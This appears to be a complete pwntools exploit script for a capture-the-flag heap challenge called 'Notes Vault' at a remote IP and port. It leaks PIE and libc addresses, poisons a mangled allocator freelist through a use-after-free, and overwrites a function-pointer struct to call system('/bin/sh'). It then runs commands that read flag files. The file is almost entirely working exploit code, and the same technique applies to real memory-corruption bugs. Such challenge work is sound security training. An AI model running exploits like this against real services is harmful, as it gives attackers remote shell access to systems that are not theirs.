#!/usr/bin/env python3
"""PWN#003 "Notes Vault" -- remote exploit (169.58.126.107:5002).

Vulnerabilities
---------------
* ``free_note`` calls ``content_free(content, size)`` but never clears
  ``notes[index]`` -> use-after-free (and repeated free).
* The bump allocator keeps per-class freelists with a mangled ``next`` pointer:
  ``stored = next ^ rol(node, 13)``.
* ``view_note`` does ``call [struct]`` with ``rdi = [struct+8]`` -> a function
  pointer call primitive once a struct is controlled.

Exploit
-------
1. ``main`` prints ``[debug] build id: &main`` -> ``pie = leak - 0x1af8``.
2. Add a class-0 note (size 0x20), free it, then view it: the freed chunk holds
   ``rol(node, 13)`` (old freelist head was NULL), so ``node = ror(leak, 13)``.
3. Freelist poison: edit the freed chunk to ``target ^ rol(node,13)``, then add
   two class-0 notes. The first pops the chunk (freelist becomes ``target``),
   the second returns ``target`` and writes our payload there.
4. Target = ``notes_storage[7]``; overwrite its struct with
   ``{default_formatter, puts@got, 0x20}``. Viewing note 7 then prints
   ``puts@got`` -> libc base.
5. Repeat the poison to write ``{system, libc+"/bin/sh", 0x18}`` into struct 7;
   viewing note 7 calls ``system("/bin/sh")``.

libc: Debian GLIBC 2.42-13 (same build as PWN#001/002): puts 0x82060,
system 0x54790, "/bin/sh" 0x1aaea4.  The leaked base is checked page-aligned.
"""
import argparse
import re
import sys
import time
from pathlib import Path

from pwn import context, log, p64, process, remote, u64

context.log_level = "error"

HERE = Path(__file__).resolve().parent

# ---- binary offsets (PIE) ----
MAIN_OFF         = 0x1AF8
NOTES_STORAGE    = 0x40E0
DEFAULT_FORMATTER = 0x1512
PUTS_GOT         = 0x3F90
STRUCT_SZ        = 0x18
VICTIM_STRUCT_IDX = 7

# ---- provided libc (Debian GLIBC 2.42-13) ----
LIBC_PUTS   = 0x82060
LIBC_SYSTEM = 0x54790
LIBC_BINSH  = 0x1AAEA4

MASK = (1 << 64) - 1


def rol(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK


def ror(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK


def start(args):
    if args.local:
        return process([args.ld, "--library-path", args.libdir, args.exe])
    return remote(args.host, args.port, timeout=8)


def cmd(io, n):
    io.recvuntil(b"> ", timeout=6)
    io.sendline(str(n).encode())


def add(io, idx, size, data):
    assert len(data) == size
    cmd(io, 1)
    io.recvuntil(b"Index (0-7): ", timeout=6)
    io.sendline(str(idx).encode())
    io.recvuntil(b"Size: ", timeout=6)
    io.sendline(str(size).encode())
    io.recvuntil(b"Content: ", timeout=6)
    io.send(data)
    io.recvuntil(b"Added.", timeout=6)


def free(io, idx):
    cmd(io, 2)
    io.recvuntil(b"Index: ", timeout=6)
    io.sendline(str(idx).encode())
    io.recvuntil(b"Freed.", timeout=6)


def edit(io, idx, data):
    cmd(io, 3)
    io.recvuntil(b"Index: ", timeout=6)
    io.sendline(str(idx).encode())
    io.recvuntil(b"Content: ", timeout=6)
    io.send(data)
    io.recvuntil(b"Edited.", timeout=6)


def view(io, idx):
    cmd(io, 4)
    io.recvuntil(b"Index: ", timeout=6)
    io.sendline(str(idx).encode())
    io.recvuntil(b"Note: ", timeout=6)
    return io.recvn(0x20, timeout=6)


def poison_to(io, victim_idx, target, chunk):
    """Poison freelist class 0 so the 2nd class-0 alloc returns `target`."""
    edit(io, victim_idx, p64(target ^ rol(chunk, 13)))


def exploit_once(args):
    io = start(args)
    try:
        io.recvuntil(b"build id: ", timeout=8)
        pie = int(io.recvline().strip(), 16) - MAIN_OFF
        if pie % 0x1000:
            raise ValueError(f"pie not aligned: {pie:#x}")
        log.info(f"pie={pie:#x}")

        struct7 = pie + NOTES_STORAGE + VICTIM_STRUCT_IDX * STRUCT_SZ

        # keep note 7 allocated so notes[7] -> struct7
        add(io, VICTIM_STRUCT_IDX, 0x20, b"G" * 0x20)

        # ---- cycle 1: leak a pool chunk, poison freelist to struct7 ----
        add(io, 0, 0x20, b"A" * 0x20)
        free(io, 0)
        leak = view(io, 0)
        chunk = ror(u64(leak[:8]), 13)
        log.info(f"chunk={chunk:#x} (mangled={u64(leak[:8]):#x})")
        poison_to(io, 0, struct7, chunk)
        add(io, 1, 0x20, b"B" * 0x20)          # pops `chunk`, freelist -> struct7
        add(io, 2, STRUCT_SZ,                   # returns struct7, writes payload
            p64(pie + DEFAULT_FORMATTER) + p64(pie + PUTS_GOT) + p64(0x20))

        # ---- leak libc through the forged struct ----
        leak2 = view(io, VICTIM_STRUCT_IDX)
        puts = u64(leak2[:8])
        libc = puts - LIBC_PUTS
        log.info(f"puts={puts:#x} libc={libc:#x}")
        if libc % 0x1000:
            raise ValueError(f"libc not aligned: {libc:#x}")

        # ---- cycle 2: rewrite struct7 -> system("/bin/sh") ----
        # Reuse chunk A (note 1) -- the class-0 freelist currently holds a
        # garbage pointer, so a fresh bump palloc would crash. Freeing note 1
        # puts a valid chunk back and we already know its address.
        free(io, 1)
        poison_to(io, 1, struct7, chunk)
        add(io, 4, 0x20, b"D" * 0x20)          # pops chunk, freelist -> struct7
        add(io, 5, STRUCT_SZ,                   # returns struct7
            p64(libc + LIBC_SYSTEM) + p64(libc + LIBC_BINSH) + p64(STRUCT_SZ))

        # ---- trigger system("/bin/sh") ----
        cmd(io, 4)
        io.recvuntil(b"Index: ", timeout=6)
        io.sendline(str(VICTIM_STRUCT_IDX).encode())
        time.sleep(0.2)
        io.sendline(b"cat /flag/flag.txt 2>/dev/null; cat flag 2>/dev/null; "
                    b"cat /flag 2>/dev/null; cat /tmp/opencode/pwn003_flag.txt 2>/dev/null; "
                    b"id; echo __DONE__")
        return io.recvrepeat(4)
    finally:
        io.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--local", action="store_true")
    ap.add_argument("--host", default="169.58.126.107")
    ap.add_argument("--port", type=int, default=5002)
    ap.add_argument("--exe", default=str(HERE / "notes"))
    ap.add_argument("--ld", default=str(HERE / "ld-linux-x86-64.so.2"))
    ap.add_argument("--libdir", default=str(HERE))
    args = ap.parse_args()

    for attempt in range(1, 9):
        try:
            out = exploit_once(args)
        except Exception as e:
            log.warning(f"attempt {attempt}: {e!r}")
            time.sleep(0.2)
            continue
        m = re.search(rb"[A-Za-z0-9_]{2,20}\{[^}\n]{1,200}\}", out)
        if m:
            print(f"[+] FLAG: {m.group(0).decode()}")
            return 0
        log.warning(f"attempt {attempt}: no flag; tail={out[-160:]!r}")
    print("[-] exploit failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
